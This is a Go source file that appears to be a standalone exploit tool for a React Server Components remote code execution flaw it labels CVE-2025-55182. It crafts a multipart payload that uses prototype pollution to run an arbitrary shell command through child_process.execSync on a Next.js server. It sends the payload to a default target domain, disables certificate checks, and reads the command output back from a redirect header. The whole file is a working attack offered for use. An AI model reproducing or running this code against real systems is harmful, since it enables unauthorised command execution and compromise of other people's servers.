package main

import (
	"crypto/sha256"
	"crypto/tls"
	"flag"
	"fmt"
	"net/http"
	"net/url"
	"os"
	"regexp"
	"strings"
	"time"
)

const (
	colorReset  = "\033[0m"
	colorRed    = "\033[91m"
	colorGreen  = "\033[92m"
	colorYellow = "\033[93m"
	colorBlue   = "\033[94m"
	colorCyan   = "\033[96m"
	colorBold   = "\033[1m"
	colorDim    = "\033[2m"
)

type Config struct {
	targetURL string
	command   string
	timeout   time.Duration
}

func main() {
	target := flag.String("t", "http://babycto.fyi", "Target URL or domain")
	cmd := flag.String("c", "id", "Command to execute")
	flag.Parse()

	showBanner()

	config := &Config{
		targetURL: normalizeURL(*target),
		command:   *cmd,
		timeout:   15 * time.Second,
	}

	showConfig(config)

	success, errType, data := exploit(config)

	if success {
		showSuccess(data)
		os.Exit(0)
	}

	showFailure(errType, data)
	os.Exit(1)
}

func showBanner() {
	banner := fmt.Sprintf(`%s%s
||%s
%s [CVE-2025-55182 React Server Components RCE]%s
`, colorRed, colorBold, colorReset, colorCyan, colorReset)
	fmt.Println(banner)
}

func showConfig(cfg *Config) {
	fmt.Printf("\n%s[*] EXPLOITATION PARAMETERS%s\n", colorBlue, colorReset)
	fmt.Printf("%s%s%s\n", colorDim, strings.Repeat("─", 60), colorReset)
	fmt.Printf("%s TARGET :%s %s\n", colorCyan, colorReset, cfg.targetURL)
	fmt.Printf("%s PAYLOAD :%s %s\n", colorCyan, colorReset, cfg.command)
	fmt.Printf("%s%s%s\n\n", colorDim, strings.Repeat("─", 60), colorReset)
}

func showSuccess(output string) {
	fmt.Printf("\n%s%s[+] EXPLOITATION SUCCESSFUL%s\n", colorGreen, colorBold, colorReset)
	fmt.Printf("%s%s%s\n", colorDim, strings.Repeat("─", 60), colorReset)

	cleaned := strings.ReplaceAll(output, " | ", "\n")
	lines := strings.Split(cleaned, "\n")
	for _, line := range lines {
		if strings.TrimSpace(line) != "" {
			fmt.Printf("%s ▸%s %s\n", colorGreen, colorReset, line)
		}
	}
	fmt.Printf("%s%s%s\n\n", colorDim, strings.Repeat("─", 60), colorReset)
}

func showFailure(errType, details string) {
	fmt.Printf("\n%s%s[X] EXPLOITATION FAILED%s\n", colorRed, colorBold, colorReset)
	fmt.Printf("%s%s%s\n", colorDim, strings.Repeat("─", 60), colorReset)

	errorMap := map[string][2]string{
		"forbidden":    {"ACCESS DENIED", "WAF/Firewall blocking detected"},
		"timeout":      {"CONNECTION TIMEOUT", "Target did not respond"},
		"ssl":          {"SSL ERROR", "Certificate validation failed - try HTTP"},
		"server_error": {"SERVER ERROR", "Target rejected payload or not vulnerable"},
		"unknown":      {"EXPLOITATION FAILED", "Target may not be vulnerable"},
	}

	msg := errorMap["unknown"]
	if m, ok := errorMap[errType]; ok {
		msg = m
	}

	fmt.Printf("%s ▸ %s%s\n", colorRed, msg[0], colorReset)
	fmt.Printf("%s ▸ %s%s\n", colorYellow, msg[1], colorReset)
	if details != "" {
		fmt.Printf("%s ▸ %s%s\n", colorDim, details, colorReset)
	}
	fmt.Printf("%s%s%s\n\n", colorDim, strings.Repeat("─", 60), colorReset)
}

func normalizeURL(rawURL string) string {
	if !strings.HasPrefix(rawURL, "http://") && !strings.HasPrefix(rawURL, "https://") {
		return "https://" + rawURL
	}
	return rawURL
}

func generateHash() string {
	hash := sha256.Sum256([]byte(fmt.Sprintf("%d", time.Now().UnixNano())))
	return fmt.Sprintf("%x", hash)[:8]
}

func generateLongHash() string {
	hash := sha256.Sum256([]byte(fmt.Sprintf("%d", time.Now().UnixNano())))
	return fmt.Sprintf("%x", hash)[:20]
}

func sanitizeCommand(cmd string) string {
	cmd = strings.ReplaceAll(cmd, "\\", "\\\\")
	cmd = strings.ReplaceAll(cmd, "'", "\\'")
	cmd = strings.ReplaceAll(cmd, "\n", "")
	return cmd
}

func buildPayload(command string) (string, string) {
	safeCmd := sanitizeCommand(command)
	injection := fmt.Sprintf(`{"then":"$1:__proto__:then","status":"resolved_model","reason":-1,"value":"{\\"then\\":\\"$B1337\\"}","_response":{"_prefix":"var res=process.mainModule.require('child_process').execSync('%s').toString().trim().replace(/\\n/g, ' | ');;throw Object.assign(new Error('NEXT_REDIRECT'),{digest: `+"`NEXT_REDIRECT;push;/login?a=${res};307;`"+`});","_chunks":"$Q2","_formData":{"get":"$1:constructor:constructor"}}}`, safeCmd)

	boundary := "----HacxMeBoundaryX9K2pLvN4MqR8TdF"

	body := fmt.Sprintf("------HacxMeBoundaryX9K2pLvN4MqR8TdF\r\n"+
		"Content-Disposition: form-data; name=\"0\"\r\n\r\n"+
		"%s\r\n"+
		"------HacxMeBoundaryX9K2pLvN4MqR8TdF\r\n"+
		"Content-Disposition: form-data; name=\"1\"\r\n\r\n"+
		"\"$@0\"\r\n"+
		"------HacxMeBoundaryX9K2pLvN4MqR8TdF\r\n"+
		"Content-Disposition: form-data; name=\"2\"\r\n\r\n"+
		"[]\r\n"+
		"------HacxMeBoundaryX9K2pLvN4MqR8TdF--\r\n", injection)

	return body, boundary
}

func exploit(cfg *Config) (bool, string, string) {
	fmt.Printf("%s[*] Initiating exploitation sequence...%s\n", colorCyan, colorReset)

	body, boundary := buildPayload(cfg.command)

	req, err := http.NewRequest("POST", cfg.targetURL, strings.NewReader(body))
	if err != nil {
		return false, "unknown", err.Error()
	}

	req.Header.Set("Next-Action", "x")
	req.Header.Set("X-Nextjs-Request-Id", generateHash())
	req.Header.Set("X-Nextjs-Html-Request-Id", generateLongHash())
	req.Header.Set("Content-Type", "multipart/form-data; boundary="+boundary)
	req.Header.Set("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:102.0) Gecko/20100101 Firefox/102.0")

	fmt.Printf("%s[*] Establishing connection to target...%s\n", colorCyan, colorReset)

	client := &http.Client{
		Timeout: cfg.timeout,
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		},
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}

	resp, err := client.Do(req)
	if err != nil {
		if strings.Contains(err.Error(), "timeout") {
			return false, "timeout", "Connection timeout after 15 seconds"
		}
		if strings.Contains(err.Error(), "certificate") {
			return false, "ssl", err.Error()
		}
		return false, "unknown", err.Error()
	}
	defer resp.Body.Close()

	return parseResponse(resp)
}

func parseResponse(resp *http.Response) (bool, string, string) {
	redirectHeader := resp.Header.Get("X-Action-Redirect")

	re := regexp.MustCompile(`/login\?a=([^;]*)`)
	match := re.FindStringSubmatch(redirectHeader)

	if len(match) > 1 {
		decoded, _ := url.QueryUnescape(match[1])
		return true, "success", decoded
	}

	switch resp.StatusCode {
	case 403:
		return false, "forbidden", "HTTP 403 Forbidden"
	case 500:
		return false, "server_error", "HTTP 500 Internal Server Error"
	default:
		return false, "unknown", fmt.Sprintf("HTTP %d", resp.StatusCode)
	}
}
